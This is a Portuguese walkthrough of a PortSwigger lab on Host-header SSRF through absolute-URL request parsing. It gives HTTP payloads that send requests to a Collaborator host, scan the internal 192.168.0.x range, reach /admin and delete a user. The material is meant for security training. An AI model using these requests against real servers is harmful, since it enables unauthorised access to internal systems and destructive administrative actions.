# Lab 06 — SSRF via Flawed Request Parsing

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing  
**Categoria:** Host Header

## Objetivo
Explorar uma falha de parsing onde o servidor valida a URL absoluta mas não o Host header, permitindo SSRF para acessar o admin interno.

## Vulnerabilidade
O servidor bloqueia modificações no header `Host` em requisições normais. Porém, quando uma URL absoluta é fornecida na request line, o servidor usa a URL para routing e validação, deixando o header `Host` livre para ser manipulado. Isso permite especificar IPs internos no `Host` sem acionar as proteções habituais.

## Passos para resolver
1. Tente modificar o Host header normalmente — é bloqueado
2. Substitua a request line para incluir URL absoluta: `GET https://LAB-ID.web-security-academy.net/ HTTP/1.1` com `Host: attacker.com`
3. Observe que agora funciona — o servidor usa a URL para routing mas o Host está livre
4. Use Burp Collaborator no Host para confirmar SSRF
5. Varre a faixa interna via Intruder com URL absoluta + Host interno: `Host: 192.168.0.§0§`
6. Identifique IP do painel admin (resposta 302)
7. Acesse `/admin` com URL absoluta + Host interno
8. Extraia CSRF token e delete carlos

## Payload
Confirmação de SSRF:
```http
GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
Host: SEU-COLLABORATOR.burpcollaborator.net

```

Varredura interna (Intruder):
```http
GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
Host: 192.168.0.§0§

```

Acesso ao admin após descobrir IP:
```http
GET https://LAB-ID.web-security-academy.net/admin HTTP/1.1
Host: 192.168.0.X

```

Deleção de carlos:
```http
POST https://LAB-ID.web-security-academy.net/admin/delete HTTP/1.1
Host: 192.168.0.X

csrf=TOKEN&username=carlos
```

## Por que funciona
Em HTTP/1.1, quando uma URL absoluta é fornecida na request line, o servidor usa essa URL para determinar o destino da requisição (importante para proxies). A validação de segurança do servidor foi implementada para verificar a URL absoluta, mas esqueceu de validar o header `Host` nesse modo de operação. O header `Host`, quando presente junto com uma URL absoluta, pode ser usado pelo backend para construir URLs internas ou para roteamento. Ao especificar um IP interno no `Host`, o servidor roteia internamente para esse backend, contornando as proteções que bloqueavam modificações normais do `Host`.
